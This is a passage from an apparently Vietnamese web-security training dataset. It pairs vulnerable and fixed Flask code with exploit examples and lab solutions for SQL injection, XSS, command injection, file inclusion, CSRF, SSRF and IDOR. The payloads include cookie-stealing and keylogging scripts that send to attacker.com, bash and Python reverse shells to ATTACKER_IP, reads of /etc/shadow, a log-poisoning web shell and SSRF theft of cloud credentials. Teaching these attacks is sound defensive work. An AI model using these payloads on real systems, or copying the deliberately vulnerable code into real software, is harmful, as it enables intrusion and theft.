        description: 'Sử dụng UNION SELECT để trích xuất data từ bảng khác trong database.',
        objective: 'Tìm table chứa admin credentials và dump password.',
        hints: [
          'Đầu tiên xác định số columns bằng ORDER BY',
          'Sử dụng UNION SELECT NULL,NULL,... để match số columns',
          'Query information_schema.tables để tìm tên bảng',
          'Query information_schema.columns để tìm tên cột',
        ],
        solution: `# Step 1: Tìm số columns
' ORDER BY 1-- (OK)
' ORDER BY 2-- (OK)  
' ORDER BY 3-- (OK)
' ORDER BY 4-- (Error) → 3 columns

# Step 2: Tìm tables
' UNION SELECT table_name,NULL,NULL FROM information_schema.tables--

# Step 3: Tìm columns trong admin table
' UNION SELECT column_name,NULL,NULL FROM information_schema.columns WHERE table_name='admin_users'--

# Step 4: Dump data
' UNION SELECT username,password,NULL FROM admin_users--`,
        tools: ['Browser', 'Burp Suite', 'SQLMap'],
        steps: [
          'Xác nhận SQL injection tồn tại',
          'Xác định số columns bằng ORDER BY',
          'Sử dụng UNION SELECT để tìm các bảng',
          'Tìm columns trong bảng mục tiêu',
          'Dump credentials',
        ],
      },
      {
        id: 'sqli-lab-3',
        title: 'SQLi Lab 3: Blind SQL Injection',
        difficulty: 'Advanced',
        category: 'SQL Injection',
        description: 'Khai thác Blind SQLi khi ứng dụng không hiển thị kết quả query trực tiếp.',
        objective: 'Sử dụng boolean-based hoặc time-based technique để trích xuất admin password.',
        hints: [
          'Quan sát sự khác biệt giữa response khi điều kiện TRUE vs FALSE',
          'Sử dụng SUBSTRING() để lấy từng ký tự',
          'Có thể dùng SLEEP() cho time-based blind SQLi',
          'SQLMap với --technique=B hoặc --technique=T rất hiệu quả ở đây',
        ],
        solution: `# Boolean-based: Lấy từng ký tự password
' AND SUBSTRING((SELECT password FROM admin WHERE id=1),1,1)='a'--
' AND SUBSTRING((SELECT password FROM admin WHERE id=1),1,1)='b'--
...tiếp tục cho đến khi tìm đúng ký tự...

# Time-based:
' AND IF(SUBSTRING((SELECT password FROM admin WHERE id=1),1,1)='a', SLEEP(5), 0)--

# Với SQLMap:
sqlmap -u "http://target/search?q=test" --technique=BT --dump`,
        tools: ['Burp Suite Intruder', 'SQLMap', 'Custom Python script'],
        steps: [
          'Xác nhận blind SQLi (true/false responses khác nhau)',
          'Xác định database type',
          'Enumerate tables',
          'Extract data character by character',
          'Hoặc sử dụng SQLMap để tự động hóa',
        ],
      },
    ],
    references: [
      { title: 'OWASP SQL Injection', url: 'https://owasp.org/www-community/attacks/SQL_Injection' },
      { title: 'PortSwigger SQL Injection', url: 'https://portswigger.net/web-security/sql-injection' },
      { title: 'SQLMap Documentation', url: 'https://sqlmap.org/' },
    ],
  },
  // === 2. XSS ===
  {
    id: 'xss',
    title: 'Cross-Site Scripting (XSS)',
    icon: 'FileText',
    category: 'Injection',
    severity: 'High',
    owaspRef: 'A03:2021 - Injection',
    description: 'XSS xảy ra khi ứng dụng chèn dữ liệu không tin cậy vào trang web mà không validate hoặc encode đúng cách. Attacker có thể thực thi scripts trong browser của nạn nhân.',
    howItWorks: `Có 3 loại XSS chính:

1. Reflected XSS: Script độc hại nằm trong URL/request, server phản hồi lại cho browser.
2. Stored XSS: Script được lưu trong database, thực thi mỗi khi ai đó xem trang.
3. DOM-based XSS: Script được thực thi hoàn toàn ở client-side thông qua DOM manipulation.

Khi script thực thi trong browser nạn nhân, nó có toàn quyền truy cập cookies, session, DOM.`,
    impact: [
      'Đánh cắp session cookies → chiếm tài khoản',
      'Keylogging - ghi lại mọi phím người dùng nhấn',
      'Chuyển hướng đến trang phishing',
      'Thay đổi nội dung trang web (defacement)',
      'Phát tán malware',
      'Thực hiện hành động thay mặt người dùng (CSRF)',
    ],
    prevention: [
      'Output encoding theo context (HTML, JS, URL, CSS)',
      'Content Security Policy (CSP) headers',
      'Input validation (whitelist approach)',
      'HTTPOnly flag cho cookies',
      'Sử dụng frameworks có auto-escaping (React, Angular)',
    ],
    examples: [
      {
        title: 'Guestbook - Stored XSS',
        vulnerableCode: `@app.route('/guestbook', methods=['GET', 'POST'])
def guestbook():
    if request.method == 'POST':
        name = request.form['name']
        message = request.form['message']
        # ❌ Lưu trực tiếp vào DB không sanitize
        db.execute("INSERT INTO guestbook (name, message) VALUES (?, ?)",
                   (name, message))
    entries = db.execute("SELECT * FROM guestbook").fetchall()
    # ❌ Template hiển thị raw HTML
    # Jinja2: {{ entry.message | safe }}  ← DANGEROUS!
    return render_template('guestbook.html', entries=entries)`,
        secureCode: `from markupsafe import escape

@app.route('/guestbook', methods=['GET', 'POST'])
def guestbook():
    if request.method == 'POST':
        name = escape(request.form['name'])
        message = escape(request.form['message'])
        # ✅ Sanitize trước khi lưu
        db.execute("INSERT INTO guestbook (name, message) VALUES (?, ?)",
                   (name, message))
    entries = db.execute("SELECT * FROM guestbook").fetchall()
    # ✅ Jinja2 auto-escaping: {{ entry.message }}
    return render_template('guestbook.html', entries=entries)

# Thêm CSP header
@app.after_request
def add_security_headers(response):
    response.headers['Content-Security-Policy'] = "default-src 'self'"
    response.headers['X-Content-Type-Options'] = 'nosniff'
    return response`,
        explanation: 'Auto-escaping trong template engine chuyển đổi < > & " \' thành HTML entities, ngăn browser parse chúng thành HTML/JS.',
        exploitExample: `# Basic XSS
<script>alert('XSS')</script>

# Cookie stealing
<script>
fetch('http://attacker.com/steal?c='+document.cookie)
</script>

# Keylogger
<script>
document.addEventListener('keypress', function(e) {
  fetch('http://attacker.com/log?key='+e.key);
});
</script>

# BeEF hook
<script src="http://attacker:3000/hook.js"></script>

# Filter bypass
<img src=x onerror="alert('XSS')">
<svg onload="alert('XSS')">
<body onload="alert('XSS')">
<input autofocus onfocus="alert('XSS')">`,
      },
      {
        title: 'Search - Reflected XSS',
        vulnerableCode: `@app.route('/search')
def search():
    query = request.args.get('q', '')
    # ❌ Reflected trực tiếp vào response
    return f'<h1>Kết quả tìm kiếm cho: {query}</h1>'`,
        secureCode: `from markupsafe import escape

@app.route('/search')
def search():
    query = request.args.get('q', '')
    # ✅ Escape output
    safe_query = escape(query)
    return f'<h1>Kết quả tìm kiếm cho: {safe_query}</h1>'`,
        explanation: 'Mọi user input hiển thị lại trên trang phải được escape để ngăn XSS.',
        exploitExample: `# Craft malicious URL
http://target.com/search?q=<script>document.location='http://attacker.com/steal?c='+document.cookie</script>

# Encoded version (URL encode)
http://target.com/search?q=%3Cscript%3Ealert(1)%3C/script%3E

# Gửi URL cho nạn nhân qua email, chat, etc.`,
      },
    ],
    relatedTools: ['BeEF', 'Burp Suite', 'XSStrike', 'OWASP ZAP'],
    labs: [
      {
        id: 'xss-lab-1',
        title: 'XSS Lab 1: Stored XSS trong Guestbook',
        difficulty: 'Beginner',
        category: 'XSS',
        description: 'Inject script vào guestbook để nó thực thi mỗi khi có người xem trang.',
        objective: 'Chèn một script alert() vào guestbook entry.',
        hints: [
          'Thử nhập HTML tags vào message field',
          'Nếu HTML render được, thử <script> tag',
          'Kiểm tra xem message có bị escape không',
        ],
        solution: `Name: Hacker
Message: <script>alert('XSS')</script>

Mỗi khi ai đó mở trang guestbook, alert box sẽ hiện lên.`,
        tools: ['Browser', 'Browser DevTools'],
        steps: [
          'Mở trang guestbook',
          'Post một message bình thường',
          'Post message với HTML: <b>bold</b>',
          'Nếu bold hiển thị, inject <script>alert(1)</script>',
          'Verify script chạy khi reload trang',
        ],
      },
      {
        id: 'xss-lab-2',
        title: 'XSS Lab 2: Cookie Stealing với XSS',
        difficulty: 'Intermediate',
        category: 'XSS',
        description: 'Sử dụng XSS để đánh cắp session cookie và gửi về attacker server.',
        objective: 'Capture session cookie của victim thông qua stored XSS.',
        hints: [
          'Sử dụng document.cookie để đọc cookies',
          'Dùng fetch() hoặc Image() để gửi data ra ngoài',
          'Set up listener trên attacker machine',
        ],
        solution: `# Payload
<script>
new Image().src="http://attacker:8000/steal?c="+document.cookie;
</script>

# Trên attacker machine:
python3 -m http.server 8000
# Hoặc netcat:
nc -lvnp 8000`,
        tools: ['Browser', 'Python HTTP Server', 'Netcat', 'BeEF'],
        steps: [
          'Set up listener trên attacker machine',
          'Inject cookie-stealing payload vào guestbook',
          'Đợi victim truy cập trang',
          'Kiểm tra logs trên attacker server',
          'Sử dụng stolen cookie để impersonate victim',
        ],
      },
    ],
    references: [
      { title: 'OWASP XSS Prevention', url: 'https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html' },
      { title: 'PortSwigger XSS', url: 'https://portswigger.net/web-security/cross-site-scripting' },
    ],
  },
  // === 3. COMMAND INJECTION ===
  {
    id: 'cmdi',
    title: 'Command Injection (OS Injection)',
    icon: 'Terminal',
    category: 'Injection',
    severity: 'Critical',
    owaspRef: 'A03:2021 - Injection',
    description: 'Command Injection xảy ra khi ứng dụng truyền dữ liệu không an toàn vào system shell. Attacker có thể thực thi lệnh hệ thống tùy ý trên server.',
    howItWorks: `Khi ứng dụng sử dụng các hàm như os.system(), subprocess.call() với shell=True, hoặc tương tự, và truyền user input trực tiếp vào command string:

os.system(f"ping -c 4 {user_input}")

Nếu user_input = "8.8.8.8; cat /etc/passwd"
Command thực thi: ping -c 4 8.8.8.8; cat /etc/passwd

Dấu ; phân tách 2 lệnh → cả ping VÀ cat đều được thực thi.`,
    impact: [
      'Thực thi bất kỳ lệnh nào trên server',
      'Đọc/ghi/xóa file hệ thống',
      'Tạo reverse shell → full control',
      'Pivot vào mạng nội bộ',
      'Cài đặt backdoor, malware',
    ],
    prevention: [
      'KHÔNG BAO GIỜ truyền user input vào system commands',
      'Sử dụng subprocess với shell=False và list arguments',
      'Whitelist validation cho input',
      'Sử dụng built-in libraries thay vì system commands',
      'Sandboxing và containerization',
    ],
    examples: [
      {
        title: 'Network Ping Utility',
        vulnerableCode: `import os

@app.route('/ping', methods=['POST'])
def ping():
    host = request.form['host']
    # ❌ VULNERABLE: Direct command injection
    output = os.popen(f'ping -c 4 {host}').read()
    return f'<pre>{output}</pre>'`,
        secureCode: `import subprocess
import re

@app.route('/ping', methods=['POST'])
def ping():
    host = request.form['host']
    
    # ✅ Whitelist validation
    if not re.match(r'^[a-zA-Z0-9.\\-]+$', host):
        return 'Invalid hostname', 400
    
    # ✅ subprocess with shell=False
    try:
        result = subprocess.run(
            ['ping', '-c', '4', host],
            capture_output=True, text=True, timeout=10
        )
        return f'<pre>{result.stdout}</pre>'
    except subprocess.TimeoutExpired:
        return 'Ping timeout', 408`,
        explanation: 'subprocess.run() với list arguments và shell=False ngăn shell injection. Regex validation đảm bảo chỉ hostname hợp lệ.',
        exploitExample: `# Command chaining
8.8.8.8; cat /etc/passwd
8.8.8.8; whoami
8.8.8.8 && id

# Reverse shell
8.8.8.8; bash -i >& /dev/tcp/attacker_ip/4444 0>&1
8.8.8.8; python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("attacker_ip",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'

# Using pipes
8.8.8.8 | cat /etc/shadow
8.8.8.8 | ls -la /

# Backticks
8.8.8.8 \`whoami\`

# $() syntax
8.8.8.8 $(cat /etc/passwd)`,
      },
    ],
    relatedTools: ['Burp Suite', 'Commix', 'Netcat', 'Metasploit'],
    labs: [
      {
        id: 'cmdi-lab-1',
        title: 'CMDi Lab 1: Basic Command Injection',
        difficulty: 'Beginner',
        category: 'Command Injection',
        description: 'Khai thác form ping đơn giản để thực thi lệnh OS.',
        objective: 'Đọc nội dung file /etc/passwd thông qua ping form.',
        hints: [
          'Thử thêm dấu ; sau IP address',
          'Thử các command separator: ;, &&, ||, |',
          'Sau dấu separator, thêm lệnh Linux bất kỳ',
        ],
        solution: `Input: 127.0.0.1; cat /etc/passwd

Các variant:
127.0.0.1 && cat /etc/passwd
127.0.0.1 | cat /etc/passwd
127.0.0.1 || cat /etc/passwd`,
        tools: ['Browser', 'Burp Suite'],
        steps: [
          'Ping bình thường: 127.0.0.1',
          'Thử injection: 127.0.0.1; id',
          'Nếu thành công: 127.0.0.1; cat /etc/passwd',
          'Thử reverse shell',
        ],
      },
      {
        id: 'cmdi-lab-2',
        title: 'CMDi Lab 2: Reverse Shell via Command Injection',
        difficulty: 'Advanced',
        category: 'Command Injection',
        description: 'Sử dụng command injection để lấy reverse shell access.',
        objective: 'Thiết lập reverse shell từ target server về attacker machine.',
        hints: [
          'Set up netcat listener trên attacker machine trước',
          'Sử dụng bash reverse shell one-liner',
          'Nếu bash bị chặn, thử python hoặc nc',
        ],
        solution: `# Trên attacker:
nc -lvnp 4444

# Payload trong ping form:
127.0.0.1; bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1

# Alternative nếu bash bị chặn:
127.0.0.1; python3 -c 'import os,socket,subprocess;s=socket.socket();s.connect(("ATTACKER_IP",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'`,
        tools: ['Netcat', 'Burp Suite', 'Metasploit'],
        steps: [
          'Start nc listener: nc -lvnp 4444',
          'Xác nhận command injection hoạt động',
          'Inject reverse shell payload',
          'Nhận shell trên listener',
          'Upgrade shell: python3 -c "import pty;pty.spawn(\'/bin/bash\')"',
        ],
      },
    ],
    references: [
      { title: 'OWASP Command Injection', url: 'https://owasp.org/www-community/attacks/Command_Injection' },
      { title: 'PayloadsAllTheThings - Command Injection', url: 'https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection' },
    ],
  },
  // === 4. FILE INCLUSION ===
  {
    id: 'lfi',
    title: 'File Inclusion (LFI/RFI)',
    icon: 'Folder',
    category: 'Path Traversal',
    severity: 'High',
    owaspRef: 'A01:2021 - Broken Access Control',
    description: 'File Inclusion cho phép attacker đọc (LFI) hoặc include file từ remote server (RFI). Local File Inclusion đặc biệt nguy hiểm khi kết hợp với các kỹ thuật như log poisoning.',
    howItWorks: `Khi ứng dụng load file dựa trên user input:

# Vulnerable code
page = request.args.get('page')
return open(f'templates/{page}').read()

# Normal request
http://target.com/view?page=about.html

# LFI attack (path traversal)
http://target.com/view?page=../../../etc/passwd

Attacker sử dụng ../ để thoát khỏi thư mục hiện tại và đọc file hệ thống.`,
    impact: [
      'Đọc file nhạy cảm: /etc/passwd, /etc/shadow, config files',
      'Đọc source code ứng dụng',
      'Remote Code Execution (qua log poisoning, PHP wrappers)',
      'Truy cập SSH keys, database credentials',
      'Thông tin thu thập cho tấn công sâu hơn',
    ],
    prevention: [
      'Whitelist các file được phép truy cập',
      'Sử dụng IDs/mapping thay vì filenames trực tiếp',
      'Chroot/sandboxing',
      'Loại bỏ ../ và ký tự đặc biệt',
      'Restrict file permissions',
    ],
    examples: [
      {
        title: 'Page Viewer - LFI',
        vulnerableCode: `@app.route('/view')
def view_page():
    page = request.args.get('page', 'home.html')
    # ❌ VULNERABLE: Path traversal
    filepath = f'templates/pages/{page}'
    try:
        with open(filepath, 'r') as f:
            content = f.read()
        return content
    except FileNotFoundError:
        return 'Page not found', 404`,
        secureCode: `import os

ALLOWED_PAGES = {'home.html', 'about.html', 'contact.html'}

@app.route('/view')
def view_page():
    page = request.args.get('page', 'home.html')
    
    # ✅ Whitelist check
    if page not in ALLOWED_PAGES:
        return 'Page not found', 404
    
    # ✅ Resolve path và verify nó nằm trong thư mục cho phép
    base_dir = os.path.realpath('templates/pages')
    filepath = os.path.realpath(os.path.join(base_dir, page))
    
    if not filepath.startswith(base_dir):
        return 'Access denied', 403
    
    with open(filepath, 'r') as f:
        return f.read()`,
        explanation: 'Whitelist + realpath check đảm bảo chỉ các file cho phép và nằm trong thư mục an toàn mới được truy cập.',
        exploitExample: `# Basic LFI - Path Traversal
?page=../../../etc/passwd
?page=....//....//....//etc/passwd
?page=..%2f..%2f..%2fetc%2fpasswd

# Đọc source code
?page=../app.py
?page=../../../var/www/html/config.php

# Null byte (PHP < 5.3)
?page=../../../etc/passwd%00

# PHP Wrappers (nếu dùng PHP)
?page=php://filter/convert.base64-encode/resource=config.php
?page=php://input  (POST: <?php system('id'); ?>)
?page=data://text/plain,<?php system('id'); ?>

# Log Poisoning (LFI → RCE)
# 1. Inject code vào log file qua User-Agent
curl -A "<?php system(\\$_GET['cmd']); ?>" http://target.com/
# 2. Include log file
?page=../../../var/log/apache2/access.log&cmd=id

# Linux interesting files
/etc/passwd
/etc/shadow
/etc/hosts
/proc/self/environ
/var/log/auth.log
/home/user/.ssh/id_rsa
/home/user/.bash_history`,
      },
    ],
    relatedTools: ['Burp Suite', 'Gobuster', 'LFISuite', 'wfuzz'],
    labs: [
      {
        id: 'lfi-lab-1',
        title: 'LFI Lab 1: Basic LFI - Read System Files',
        difficulty: 'Beginner',
        category: 'File Inclusion',
        description: 'Khai thác page viewer để đọc /etc/passwd.',
        objective: 'Đọc nội dung file /etc/passwd thông qua LFI.',
        hints: [
          'Quan sát URL parameter khi navigate giữa các trang',
          'Thử thay đổi filename thành path traversal',
          'Sử dụng ../ để đi lên thư mục cha',
        ],
        solution: `URL: http://target.com/view?page=../../../etc/passwd

Nếu bị filter, thử:
?page=....//....//....//etc/passwd
?page=..%2f..%2f..%2fetc%2fpasswd`,
        tools: ['Browser', 'Burp Suite'],
        steps: [
          'Xem URL khi chuyển trang: ?page=about.html',
          'Thử ?page=../../../etc/passwd',
          'Nếu bị chặn, thử encoding hoặc double traversal',
          'Đọc thêm: /etc/hosts, /proc/version',
        ],
      },
    ],
    references: [
      { title: 'OWASP Path Traversal', url: 'https://owasp.org/www-community/attacks/Path_Traversal' },
      { title: 'HackTricks - File Inclusion', url: 'https://book.hacktricks.xyz/pentesting-web/file-inclusion' },
    ],
  },
  // === 5. CSRF ===
  {
    id: 'csrf',
    title: 'Cross-Site Request Forgery (CSRF)',
    icon: 'Repeat',
    category: 'Session Management',
    severity: 'High',
    owaspRef: 'A01:2021 - Broken Access Control',
    description: 'CSRF buộc người dùng đã xác thực thực hiện hành động không mong muốn trên ứng dụng web. Attacker tạo một trang web/email chứa request giả mạo.',
    howItWorks: `1. Victim đăng nhập vào bank.com (có session cookie)
2. Victim truy cập trang web của attacker
3. Trang attacker chứa: <img src="http://bank.com/transfer?to=attacker&amount=1000">
4. Browser tự động gửi request KÈM session cookie
5. Bank.com thực hiện chuyển tiền vì request hợp lệ (có cookie)`,
    impact: [
      'Thay đổi email/password tài khoản',
      'Chuyển tiền trái phép',
      'Thay đổi cài đặt tài khoản',
      'Thực hiện mua hàng',
      'Xóa dữ liệu',
    ],
    prevention: [
      'CSRF Tokens (synchronizer token pattern)',
      'SameSite Cookie attribute',
      'Double Submit Cookie',
      'Custom request headers',
      'Re-authentication cho sensitive actions',
    ],
    examples: [
      {
        title: 'Password Change Form',
        vulnerableCode: `@app.route('/change-password', methods=['POST'])
@login_required
def change_password():
    # ❌ No CSRF token verification
    new_password = request.form['new_password']
    user = get_current_user()
    user.password = hash_password(new_password)
    db.commit()
    return 'Password changed!'

# Template (no CSRF token):
# <form method="POST" action="/change-password">
#   <input name="new_password" type="password">
#   <button>Change</button>
# </form>`,
        secureCode: `from flask_wtf.csrf import CSRFProtect
csrf = CSRFProtect(app)

@app.route('/change-password', methods=['POST'])
@login_required
def change_password():
    # ✅ CSRF token auto-verified by Flask-WTF
    new_password = request.form['new_password']
    old_password = request.form['old_password']
    
    user = get_current_user()
    # ✅ Verify old password
    if not check_password_hash(user.password, old_password):
        return 'Invalid current password', 403
    
    user.password = hash_password(new_password)
    db.commit()
    return 'Password changed!'

# Template (with CSRF token):
# <form method="POST" action="/change-password">
#   {{ csrf_token() }}
#   <input name="old_password" type="password">
#   <input name="new_password" type="password">
#   <button>Change</button>
# </form>

# Set SameSite cookie
app.config['SESSION_COOKIE_SAMESITE'] = 'Lax'`,
        explanation: 'CSRF token là một giá trị ngẫu nhiên, duy nhất cho mỗi session, được nhúng trong form. Server kiểm tra token này với mỗi request.',
        exploitExample: `<!-- Attacker's page: evil.html -->
<html>
<body>
<h1>You won a prize! Click here!</h1>

<!-- Hidden form auto-submit -->
<form id="csrf-form" action="http://target.com/change-password" method="POST">
  <input type="hidden" name="new_password" value="hacked123">
</form>

<script>
  document.getElementById('csrf-form').submit();
</script>

</body>
</html>

<!-- Hoặc dùng Image tag (GET request) -->
<img src="http://target.com/delete-account?confirm=yes" style="display:none">

<!-- Ajax-based CSRF -->
<script>
fetch('http://target.com/api/change-email', {
  method: 'POST',
  credentials: 'include',
  headers: {'Content-Type': 'application/json'},
  body: JSON.stringify({email: 'attacker@evil.com'})
});
</script>`,
      },
    ],
    relatedTools: ['Burp Suite', 'OWASP ZAP', 'Browser DevTools'],
    labs: [
      {
        id: 'csrf-lab-1',
        title: 'CSRF Lab 1: Password Change',
        difficulty: 'Intermediate',
        category: 'CSRF',
        description: 'Tạo trang HTML độc hại để thay đổi password của victim.',
        objective: 'Craft CSRF attack để đổi password victim mà họ không biết.',
        hints: [
          'Tạo file HTML với hidden form',
          'Form action trỏ đến change-password endpoint',
          'Sử dụng JavaScript auto-submit',
        ],
        solution: `Tạo file evil.html với hidden form tự động submit đến endpoint change-password.`,
        tools: ['Browser', 'Text Editor'],
        steps: [
          'Phân tích form change-password (action, method, params)',
          'Tạo HTML page với hidden form copy parameters',
          'Thêm JavaScript auto-submit',
          'Host trên web server',
          'Lừa victim truy cập trang này',
        ],
      },
    ],
    references: [
      { title: 'OWASP CSRF', url: 'https://owasp.org/www-community/attacks/csrf' },
      { title: 'PortSwigger CSRF', url: 'https://portswigger.net/web-security/csrf' },
    ],
  },
  // === 6. SSRF ===
  {
    id: 'ssrf',
    title: 'Server-Side Request Forgery (SSRF)',
    icon: 'Globe',
    category: 'Server-Side',
    severity: 'Critical',
    owaspRef: 'A10:2021 - SSRF',
    description: 'SSRF cho phép attacker khiến server thực hiện HTTP requests đến địa chỉ tùy ý, bao gồm internal network, cloud metadata services, và internal services.',
    howItWorks: `Khi ứng dụng fetch URL do user cung cấp:

# Vulnerable
url = request.args.get('url')
response = requests.get(url)
return response.text

# Attacker request:
?url=http://169.254.169.254/latest/meta-data/  (AWS metadata)
?url=http://localhost:6379/  (Internal Redis)
?url=http://192.168.1.1/admin  (Internal admin panel)

Server thực hiện request thay mặt attacker, bypass firewall rules.`,
    impact: [
      'Truy cập internal services (Redis, Elasticsearch, etc.)',
      'Đọc cloud metadata (AWS/GCP/Azure credentials)',
      'Port scanning internal network',
      'Bypass firewalls và access controls',
      'Remote Code Execution (trong một số trường hợp)',
    ],
    prevention: [
      'Whitelist allowed URLs/domains',
      'Block private IP ranges',
      'Disable HTTP redirects',
      'Sử dụng network segmentation',
      'IMDSv2 cho cloud instances',
    ],
    examples: [
      {
        title: 'URL Fetcher / Preview',
        vulnerableCode: `import requests

@app.route('/fetch')
def fetch_url():
    url = request.args.get('url')
    # ❌ No URL validation
    resp = requests.get(url)
    return resp.text`,
        secureCode: `import requests
from urllib.parse import urlparse
import ipaddress

BLOCKED_RANGES = [
    ipaddress.ip_network('10.0.0.0/8'),
    ipaddress.ip_network('172.16.0.0/12'),
    ipaddress.ip_network('192.168.0.0/16'),
    ipaddress.ip_network('127.0.0.0/8'),
    ipaddress.ip_network('169.254.0.0/16'),
]

@app.route('/fetch')
def fetch_url():
    url = request.args.get('url')
    parsed = urlparse(url)
    
    # ✅ Validate scheme
    if parsed.scheme not in ('http', 'https'):
        return 'Invalid scheme', 400
    
    # ✅ Resolve hostname and check IP
    import socket
    ip = socket.gethostbyname(parsed.hostname)
    ip_addr = ipaddress.ip_address(ip)
    
    for network in BLOCKED_RANGES:
        if ip_addr in network:
            return 'Access denied', 403
    
    resp = requests.get(url, allow_redirects=False, timeout=5)
    return resp.text`,
        explanation: 'Validate URL scheme, resolve DNS, check IP against blocked ranges, disable redirects.',
        exploitExample: `# AWS Metadata
?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/

# Internal services
?url=http://localhost:6379/INFO  (Redis)
?url=http://localhost:9200/_cat/indices  (Elasticsearch)
?url=http://localhost:8500/v1/agent/members  (Consul)

# Internal network scanning
?url=http://192.168.1.1
?url=http://10.0.0.1:8080/admin

# File read via file://
?url=file:///etc/passwd

# Bypass filters
?url=http://127.0.0.1 → http://0x7f000001
?url=http://127.0.0.1 → http://2130706433
?url=http://127.0.0.1 → http://0177.0.0.1`,
      },
    ],
    relatedTools: ['Burp Suite', 'SSRFmap', 'OWASP ZAP'],
    labs: [
      {
        id: 'ssrf-lab-1',
        title: 'SSRF Lab 1: SSRF to Cloud Metadata',
        difficulty: 'Intermediate',
        category: 'SSRF',
        description: 'Khai thác URL fetcher để truy cập AWS metadata service.',
        objective: 'Đọc IAM credentials từ cloud metadata endpoint.',
        hints: [
          'AWS metadata service: 169.254.169.254',
          'Endpoint: /latest/meta-data/',
          'IAM creds: /latest/meta-data/iam/security-credentials/',
        ],
        solution: `?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
→ Tìm role name
?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/[ROLE_NAME]
→ Lấy Access Key, Secret Key, Token`,
        tools: ['Browser', 'curl', 'Burp Suite'],
        steps: [
          'Identify URL fetcher functionality',
          'Test with external URLs',
          'Try internal: http://localhost',
          'Try metadata: http://169.254.169.254/latest/meta-data/',
          'Enumerate và extract credentials',
        ],
      },
    ],
    references: [
      { title: 'OWASP SSRF', url: 'https://owasp.org/www-community/attacks/Server_Side_Request_Forgery' },
      { title: 'PortSwigger SSRF', url: 'https://portswigger.net/web-security/ssrf' },
    ],
  },
  // === 7. IDOR ===
  {
    id: 'idor',
    title: 'Insecure Direct Object Reference (IDOR)',
    icon: 'Key',
    category: 'Access Control',
    severity: 'High',
    owaspRef: 'A01:2021 - Broken Access Control',
    description: 'IDOR xảy ra khi ứng dụng sử dụng user-supplied input để truy cập objects trực tiếp mà không kiểm tra authorization.',
    howItWorks: `# URL bình thường
http://target.com/api/user/123/profile  → User 123's profile

# Attacker thay đổi ID
http://target.com/api/user/124/profile  → User 124's profile (unauthorized!)
http://target.com/api/invoice/1001  → Someone else's invoice

Server không kiểm tra xem user hiện tại có quyền truy cập object đó không.`,
    impact: [
      'Xem thông tin người dùng khác',
      'Sửa đổi dữ liệu của người khác',
      'Xóa resources không thuộc sở hữu',
      'Download file riêng tư',
      'Escalation từ user thường lên admin',
    ],
    prevention: [
      'Kiểm tra authorization cho MỌI request',
      'Sử dụng indirect references (UUIDs thay vì sequential IDs)',
      'Session-based access control',
      'Implement proper access control middleware',
    ],
    examples: [
      {
        title: 'User Profile API',
        vulnerableCode: `@app.route('/api/user/<int:user_id>/profile')
@login_required
def get_profile(user_id):
    # ❌ No authorization check - any logged in user can access any profile
    user = db.execute("SELECT * FROM users WHERE id = ?", (user_id,)).fetchone()
    return jsonify(user)`,
        secureCode: `@app.route('/api/user/<int:user_id>/profile')
@login_required
def get_profile(user_id):
    # ✅ Check authorization
    if current_user.id != user_id and not current_user.is_admin:
        return jsonify({'error': 'Forbidden'}), 403
    
    user = db.execute("SELECT * FROM users WHERE id = ?", (user_id,)).fetchone()
    return jsonify(user)`,
        explanation: 'Luôn kiểm tra xem user hiện tại có quyền truy cập resource được yêu cầu hay không.',
        exploitExample: `# Enumerate user profiles
GET /api/user/1/profile
GET /api/user/2/profile
GET /api/user/3/profile
...

# Burp Intruder:
1. Capture request
2. Send to Intruder
3. Set payload position trên user ID
4. Payload: Numbers 1-1000
5. Filter responses có data

# Script tự động
for i in range(1, 1000):
    r = requests.get(f'http://target.com/api/user/{i}/profile', cookies=session_cookie)
    if r.status_code == 200:
        print(f"User {i}: {r.json()}")`,
      },
    ],
    relatedTools: ['Burp Suite Intruder', 'OWASP ZAP', 'Autorize (Burp Extension)'],
    labs: [
      {
        id: 'idor-lab-1',
        title: 'IDOR Lab 1: Access Other Users Data',
        difficulty: 'Beginner',
        category: 'IDOR',
        description: 'Truy cập profile và data của users khác bằng cách thay đổi ID.',
        objective: 'Đọc được admin profile (ID=1) từ tài khoản user thường.',
        hints: [
          'Đăng nhập bằng tài khoản user thường',
          'Quan sát URL khi xem profile của mình',
          'Thay đổi ID trong URL',
        ],
        solution: `1. Đăng nhập: user/password
2. Xem profile: /api/user/5/profile (your ID = 5)
3. Thay đổi: /api/user/1/profile → Admin's data!`,
        tools: ['Browser', 'Burp Suite'],
        steps: [
          'Đăng nhập vào ứng dụng',
          'Truy cập profile của mình, note URL pattern',
          'Thay đổi user ID thành 1',
          'Quan sát response - admin data exposed',
          'Thử enumerate thêm IDs',
        ],
      },
    ],
    references: [
      { title: 'OWASP IDOR', url: 'https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/05-Authorization_Testing/04-Testing_for_Insecure_Direct_Object_References' },
      { title: 'PortSwigger Access Control', url: 'https://portswigger.net/web-security/access-control/idor' },
    ],
  },
  // === 8. XXE ===
  {
    id: 'xxe',
    title: 'XML External Entity (XXE)',
    icon: 'FileKey',
    category: 'Injection',
    severity: 'High',
    owaspRef: 'A05:2021 - Security Misconfiguration',
    description: 'XXE xảy ra khi XML input chứa tham chiếu đến external entity được xử lý bởi XML parser cấu hình yếu. Có thể dẫn đến đọc file, SSRF, và DoS.',
    howItWorks: `XML cho phép định nghĩa "entities" - biến đặc biệt có thể tham chiếu đến external resources:

<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>

Khi XML parser xử lý, &xxe; được thay thế bằng nội dung /etc/passwd.`,
    impact: [
      'Đọc file hệ thống',
      'SSRF (Server-Side Request Forgery)',
      'Denial of Service (Billion Laughs attack)',
      'Port scanning internal network',
      'Remote Code Execution (trong một số trường hợp)',
    ],
    prevention: [
      'Disable DTD processing',
      'Disable external entities',
